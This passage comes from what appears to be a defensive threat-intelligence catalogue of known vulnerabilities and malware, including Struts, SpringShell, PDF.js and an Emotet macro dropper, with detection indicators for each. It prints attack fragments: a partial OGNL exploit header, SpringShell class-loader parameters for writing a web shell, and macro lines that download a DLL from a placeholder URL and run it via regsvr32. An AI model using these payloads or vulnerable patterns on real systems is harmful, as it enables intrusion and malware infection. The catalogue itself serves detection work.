- **Technique**: Attacker crafts a malicious PDF with a FontMatrix containing injected JavaScript code. PDF.js parses the PDF and passes the malicious FontMatrix value into the font rendering logic. The dynamically generated function executes the injected JavaScript code in the context of the viewer.
- **Pattern**: `Attacker crafts a malicious PDF with a FontMatrix → PDF.js parses the PDF and passes the malicious Fon → The dynamically generated function executes the in`
- **Indicators**:
  - `Use of new Function with input derived from PDF metadata`
  - `Direct injection of PDF metadata (e.g., FontMatrix) into executable code`
  - `No sanitization or validation of cmds array before code generation`
  - `Dynamic construction of JavaScript code during PDF rendering`
  - `Non-numeric or string values in FontMatrix array`
  - `Dynamic use of Function or eval with input derived from PDF metadata during PDF rendering`
  - `Execution of JavaScript code originating from PDF metadata fields such as FontMatrix`
  - `Unexpected JavaScript execution triggered by opening or rendering a PDF file`
- **Code Example**:
  ```
  // If we can, compile cmds into JS for MAXIMUM SPEED...
if (this.isEvalSupported && FeatureTest.isEvalSupported) {
  const jsBuf = [];
  for (const current of cmds) {
    const args = current.args !== undefined ? current.args.join(",") : "";
    jsBuf.push("c.", current.cmd, "(", args, ");\n");
  }
  // eslint-disable-next-line no-new-func
  console.log(jsBuf.join(""));
  return (this.compiledGlyphs[character] = new Function(
    "c",
    "size",
    jsBuf.join("")
  ));
}
  ```
- **Why Malicious**: Dynamically generating and executing code from untrusted PDF metadata using the Function constructor is highly dangerous, as it allows attackers to inject and execute arbitrary JavaScript code.
- **How to Distinguish**: Violated expectations: Normal PDF rendering should never execute JavaScript derived from document metadata. The use of Function with attacker-controlled input is a severe violation of secure coding practices and breaks the  | Legitimate use: Dynamic code generation for performance optimization may be used in trusted, internal contexts with strictly validated input, but never with untrusted user-supplied data such as PDF metadata.
- **Source**: IntelliGraph: pdfjs-dist (npm)

---
## [0a3ab7cdaaa9] The affected versions of Apache Struts contain a critical vulnerability (CVE-202

- **Layer**: code
- **Goal**: The affected versions of Apache Struts contain a critical vulnerability (CVE-2023-50164) in the file upload mechanism. This flaw allows attackers to manipulate file upload parameters to perform path traversal, enabling arbitrary file overwrite and potentially remote code execution. Exploiting this v
- **Technique**: Attacker crafts a malicious HTTP file upload request with a filename parameter containing path traversal sequences (e.g., '../../webapps/ROOT/shell.jsp'). The vulnerable MultiPartRequestWrapper processes the upload and writes the file to the attacker-specified location, potentially overwriting critical files or placing a web shell.
- **Pattern**: `Attacker crafts a malicious HTTP file upload reque → The vulnerable MultiPartRequestWrapper processes t`
- **Indicators**:
  - `Use of user-supplied filename parameter in file system operations without sanitization`
  - `Absence of checks for path traversal sequences (e.g., '../', '..\') in filename`
  - `Ability to write files to locations outside the intended upload directory`
  - `Potential to overwrite existing files, including application or configuration files`
  - `File uploads resulting in files being written outside the intended upload directory`
  - `HTTP requests to file upload endpoints with filename parameters containing path traversal sequences `
  - `Unexpected overwriting of existing files on the server immediately following file upload events`
  - `Presence of uploaded files in sensitive directories such as web root (e.g., /webapps/ROOT/), configu`
- **Code Example**:
  ```
  // Pseudocode representing the vulnerable logic
String fileName = request.getParameter("filename");
File uploadedFile = new File(uploadDir, fileName);
inputStream.transferTo(uploadedFile);
  ```
- **Why Malicious**: Directly using user-supplied input for file paths without validation is a well-known security anti-pattern. This enables attackers to craft filenames with path traversal sequences (such as '../') to escape the intended upload directory and overwrite arbitrary files on the server, which can lead to privilege escalation or remote code execution.
- **How to Distinguish**: Violated expectations: A secure file upload handler must sanitize and validate all user-supplied filenames, ensuring files are only written within a designated directory and cannot overwrite critical system or application f | Legitimate use: Legitimate file upload features may allow users to specify filenames for their uploads, but must always sanitize input to remove path traversal characters and restrict file writes to a safe, applicati
- **Source**: IntelliGraph: Apache Struts (Maven (Java ecosystem))

---
## [2ba9c9b01ac6] The affected versions of Apache Struts contained a critical remote code executio

- **Layer**: code
- **Goal**: The affected versions of Apache Struts contained a critical remote code execution (RCE) vulnerability (CVE-2017-5638) that allowed attackers to execute arbitrary code on servers running vulnerable Struts applications. This vulnerability was widely exploited, including in the Equifax breach, due to t
- **Technique**: Attacker identifies a web application running a vulnerable version of Apache Struts. Attacker sends a specially crafted HTTP request with a malicious Content-Type header containing OGNL expressions to the vulnerable endpoint. The vulnerable Jakarta Multipart parser in Struts evaluates the OGNL expression from the Content-Type header, resulting in arbitrary code execution on the server. Attacker gains remote access to the server, enabling data exfiltration, installation of backdoors, or further l
- **Pattern**: `Attacker identifies a web application running a vu → Attacker sends a specially crafted HTTP request wi → The vulnerable Jakarta Multipart parser in Struts → Attacker gains remote access to the server`
- **Indicators**:
  - `OGNL expression evaluation triggered by Content-Type HTTP header`
  - `Presence of OGNL syntax (${...} or %{...}) in HTTP headers`
  - `Arbitrary command execution initiated by the web server process in response to HTTP requests`
  - `No authentication or authorization required for exploit to succeed`
  - `OGNL expression evaluation triggered by HTTP headers, especially Content-Type`
  - `Unexpected process execution (e.g., /bin/bash, cmd.exe) by the web server process`
  - `Inbound HTTP requests with Content-Type headers containing OGNL syntax (%{...} or ${...})`
  - `Presence of vulnerable Struts JAR files (e.g., struts2-core-2.3.5.jar, struts2-core-2.3.31.jar) in a`
- **Code Example**:
  ```
  When a vulnerable Apache Struts application receives an HTTP request with a specially crafted Content-Type header, the Jakarta Multipart parser evaluates the header value as an OGNL expression. If the header contains malicious OGNL code, it is executed in the server context, allowing arbitrary command execution. Example attack request:

POST /struts2-showcase/upload.action HTTP/1.1
Host: victim.com
Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_member
  ```
- **Why Malicious**: The code path unsafely evaluates user-supplied HTTP header values as OGNL expressions, directly enabling attackers to inject and execute arbitrary code on the server without authentication.
- **How to Distinguish**: Violated expectations: Normally, HTTP headers are treated as untrusted data and never executed as code. The vulnerability violates this expectation by interpreting header values as executable OGNL, leading to remote code ex | Legitimate use: OGNL expressions are legitimately used for internal data binding and expression evaluation within Struts, but should never be controllable by external user input such as HTTP headers.
- **Source**: IntelliGraph: Apache Struts (Maven (Java ecosystem))

---
## [850b0d1fb61f] The vulnerability (CVE-2022-22965, 'SpringShell') allows remote attackers to exp

- **Layer**: code
- **Goal**: The vulnerability (CVE-2022-22965, 'SpringShell') allows remote attackers to exploit Spring Web's data binding mechanism to manipulate internal ClassLoader and Tomcat attributes via crafted HTTP POST requests. This enables arbitrary file write and remote code execution (RCE) on affected Spring Web a
- **Technique**: Attacker identifies a POST endpoint in the Spring application that accepts POJOs and performs data binding on user input. Attacker sends a crafted HTTP POST request with class.module.classLoader.* parameters to reconfigure Tomcat's logging pipeline, specifying a .jsp file with attacker-controlled content. Attacker triggers a logging event (or relies on normal application logging) to ensure the malicious code is written to the new .jsp file. Attacker accesses the new .jsp file via HTTP GET, causi
- **Pattern**: `Attacker identifies a POST endpoint in the Spring → Attacker sends a crafted HTTP POST request with cl → Attacker triggers a logging event (or relies on no → Attacker accesses the new .jsp file via HTTP GET`
- **Indicators**:
  - `HTTP POST parameters with names starting with class.module.classLoader.*`
  - `Modification of Tomcat pipeline attributes (e.g., directory, suffix, prefix, pattern) via HTTP input`
  - `Creation of .jsp files in webapps/ROOT or other web-accessible directories`
  - `pattern parameter containing web shell or executable code payload`
  - `Unexpected .jsp files appearing in web root or webapps/ROOT directory`
  - `HTTP POST requests with parameters prefixed by class.module.classLoader.* targeting Spring Web endpo`
  - `Unexpected changes to Tomcat logging configuration at runtime via HTTP input`
  - `Creation of new .jsp files in web-accessible directories (e.g., webapps/ROOT)`
- **Code Example**:
  ```
  class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=&
class.module.classLoader.resources.context.parent.pipeline.first.prefix=ohno&
class.module.classLoader.resources.context.parent.pipeline.first.pattern=[WEB_SHELL_CODE_GOES_HERE]
  ```
- **Why Malicious**: This behavior allows external, untrusted input to reconfigure Tomcat's internal logging pipeline and write arbitrary files to the web root, which is a clear violation of application security boundaries and enables code execution.
- **How to Distinguish**: Violated expectations: Normal Spring Web applications should never allow user-supplied POST parameters to alter ClassLoader or Tomcat context attributes, nor should they permit arbitrary file creation in web-accessible dire | Legitimate use: Legitimate configuration of Tomcat logging and file creation is performed by administrators through secure configuration files or management interfaces, never via user HTTP requests or data binding.
- **Source**: IntelliGraph: Spring Framework (Spring Web) (Maven (Java ecosystem))

---
## [6cff88f26a9e] The Excel file contains a hidden Excel 4.0 macro that automatically downloads an

- **Layer**: code
- **Goal**: The Excel file contains a hidden Excel 4.0 macro that automatically downloads and executes a malicious DLL payload (Emotet) from attacker-controlled servers when the document is opened and macros are enabled. This enables remote code execution, further compromise, and deployment of additional malwar
- **Technique**: User receives phishing email with a password-protected ZIP attachment containing the malicious Excel file. User opens K-1 form.xls and enables macros, triggering the hidden Excel 4.0 macro. Macro downloads Emotet DLL from attacker-controlled URLs and executes it via regsvr32.exe. Emotet DLL self-replicates, randomizes its name and location in System32, and re-executes via regsvr32.exe. Emotet attempts to contact multiple C2 servers for further instructions or payloads.
- **Pattern**: `User receives phishing email with a password-prote → User opens K-1 form.xls and enables macros → Macro downloads Emotet DLL from attacker-controlle → Emotet DLL self-replicates → Emotet attempts to contact multiple C2 servers for`
- **Indicators**:
  - `Excel_BuiltIn_Auto_Open macro for automatic execution on file open`
  - `Macro code hidden in protected or hidden worksheet cells (e.g., column G)`
  - `Use of URLDownloadToFileA to download files from external URLs`
  - `EXEC call to launch regsvr32.exe on a recently downloaded DLL`
  - `Downloaded DLLs saved as oxnv1.ooccxx through oxnv4.oocccxx`
  - `Presence of Excel 4.0 macro (XLM) with auto-execution via Excel_BuiltIn_Auto_Open`
  - `Macros invoking URLDownloadToFileA and EXEC to download and execute binaries`
  - `Execution of regsvr32.exe on DLLs located outside standard system directories or with suspicious/ran`
- **Code Example**:
  ```
  Excel_BuiltIn_Auto_Open macro in a cell (hidden in column G) that executes a command to download a payload from one of several URLs and saves it as oxnv1.ooccxx through oxnv4.oocccxx, then launches it via regsvr32.exe:

=CALL("urlmon","URLDownloadToFileA","JJJJC",0,"http://[malicious_url]/[path]","..\oxnv1.ooccxx",0,0)
=EXEC("C:\Windows\System32\regsvr32.exe /S ..\oxnv1.ooccxx")
  ```
- **Why Malicious**: The use of Excel 4.0 (XLM) macros, especially hidden in protected worksheets and triggered automatically on file open, is highly unusual in legitimate documents. The macro's behavior of downloading and executing binaries from the internet is a clear indicator of malicious intent.
- **How to Distinguish**: Violated expectations: Legitimate Excel documents do not contain macros that download and execute code from external sources. Normal macros are used for automating spreadsheet tasks, not for invoking system-level commands o | Legitimate use: Some enterprise automation may use macros to download templates or data, but never to download and execute binaries or invoke regsvr32.exe.
- **Source**: IntelliGraph: K-1 form.xls (Emotet delivery via Excel macro) (malicious email attachment (Excel macro))

---
## [f94887c8be39] The affected versions of Apache Struts2 contain a critical path traversal vulner

- **Layer**: code
- **Goal**: The affected versions of Apache Struts2 contain a critical path traversal vulnerability (CVE-2024-53677) in the file upload mechanism. This flaw allows attackers to upload files to arbitrary and restricted directories on the server by exploiting unsanitized user input in file path construction. Succ
- **Technique**: Attacker crafts a file upload request with the uploadPath parameter containing directory traversal sequences (e.g., ../../../../webapps/ROOT/shell.jsp) to target sensitive directories. The server processes the upload and writes the file to the attacker-specified path, which may be outside the intended upload directory due to lack of input validation. Attacker accesses the uploaded file (such as a web shell) via the web server, sending HTTP requests to the malicious file to execute arbitrary comm
- **Pattern**: `Attacker crafts a file upload request with the upl → The server processes the upload and writes the fil → Attacker accesses the uploaded file (such as a web`
- **Indicators**:
  - `Direct concatenation of user input into file path construction`
  - `Absence of path sanitization or canonicalization checks`
  - `Ability to write files outside the intended upload directory`
  - `Use of File or FileOutputStream with user-controlled paths`
  - `File uploads resulting in files being written outside the intended upload directory, especially to w`
  - `File paths in upload requests containing directory traversal patterns such as ../ or ..\`
  - `Creation of executable files (e.g., .jsp, .php, .exe) in web-accessible or restricted directories`
  - `Presence of uploaded files in non-standard or restricted directories (e.g., webapps/ROOT/)`
- **Code Example**:
  ```
  // Pseudocode representing the vulnerable logic
String uploadPath = request.getParameter("uploadPath");
File file = new File(baseDirectory, uploadPath);
fileOutputStream = new FileOutputStream(file);
// ... write uploaded data to file
  ```
- **Why Malicious**: The code directly incorporates user-supplied input into the file path without any sanitization or validation, allowing attackers to specify paths containing directory traversal sequences (e.g., ../). This enables writing files to arbitrary locations, which is a well-known security vulnerability.
- **How to Distinguish**: Violated expectations: Secure file upload handlers must strictly validate and sanitize user input, ensuring files are only written within designated directories and preventing directory traversal. The vulnerable code fails  | Legitimate use: Legitimate file upload features allow users to upload files to a server-controlled directory, but should never permit users to specify arbitrary file paths or use directory traversal. Any deviation fr
- **Source**: IntelliGraph: Apache Struts2 (Maven)

---
